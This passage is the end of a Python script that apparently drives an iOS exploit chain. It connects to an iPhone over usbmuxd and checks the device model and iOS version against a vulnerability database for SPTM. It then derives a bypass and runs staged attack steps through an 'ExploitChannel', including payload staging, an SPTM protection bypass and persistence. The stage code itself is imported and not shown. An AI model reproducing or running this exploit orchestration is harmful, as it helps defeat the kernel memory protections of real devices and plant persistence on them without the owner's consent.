        print(f"[!] could not talk to the device over usbmuxd: {e}")
        print("[!] if it was just plugged in: unlock the iPhone and tap 'Trust' on the")
        print("[!] 'Trust This Computer?' prompt, then re-run")
        return 1

    print(f"[*] device : {device.name} — {device.model}, iOS {device.ios} ({device.build})")

    if device.model != TARGET_MODEL:
        print(f"[!] connected device is {device.model}, expected {TARGET_MODEL} — aborting")
        return 1

    db_entry = resolve_db_entry(device.ios)
    state = "PATCHED (bypass still usable)" if db_entry["patched"] else "VULNERABLE (direct path open)"
    print(f"[*] SPTM   : iOS {device.ios} -> {state} — vector: {db_entry['vector']}")
    print(f"[*] SPTM   : DB resolution: {db_entry.get('resolved', 'exact')}")

    findings_path = write_findings(device, db_entry)
    print(f"[+] findings written: {findings_path}")

    # Derive the bypass from the diff we just wrote — strategy, level bound,
    # and check inventory all come from the file, not from constants.
    constraints = load_bypass_constraints(device, findings_path)
    print(f"[*] bypass : parsed from {constraints.source}")
    print(f"[*] bypass : diff-derived — vector '{constraints.vector}', "
          f"level_max={constraints.level_max}, "
          f"level_check={constraints.has_level_check}, "
          f"owner_check={constraints.has_owner_check}")

    if args.dry_run:
        print("[*] dry-run — skipping stage run")
        return 0

    stages = ["B", "C", "D", "E"] if args.stage == "all" else [args.stage]
    print(f"[*] stages : {' -> '.join(stages)}")
    mode = f"app {args.app_host}:{args.app_port}" if args.app_host else "lockdown staging service"
    print(f"[*] mode   : {mode}")

    persist_addr = args.persist_addr
    if persist_addr is None and offsets:
        persist_addr = offsets.get("sptm_reenable_addr")

    channel = ExploitChannel(device, app_host=args.app_host, app_port=args.app_port)
    try:
        channel.connect()
        channel.open()
        bypass = SPTMBypass(channel, constraints)
        print(f"[*] bypass : strategy — {bypass.strategy}")

        if "B" in stages:
            run_stage_b(channel, payload_out=args.payload_out)
        if "C" in stages:
            run_stage_c(channel, bypass, device, offsets=offsets)
        if "D" in stages:
            run_stage_d(channel, bypass, persist_addr=persist_addr)
        if "E" in stages:
            from sptm_tweak import run_stage_e
            run_stage_e(channel, bypass, device,
                        tweaks_json=args.tweaks_json, offsets=offsets)

        print("[+] stage plan complete")
        return 0
    except Exception as e:
        print(f"[!] stage run failed: {e}")
        print("[!] is the on-device staging stub running (or SPBY Helper open with 'Start helper')?")
        print("[!] (findings diff is still valid)")
        return 1
    finally:
        channel.close()


if __name__ == "__main__":
    sys.exit(main())
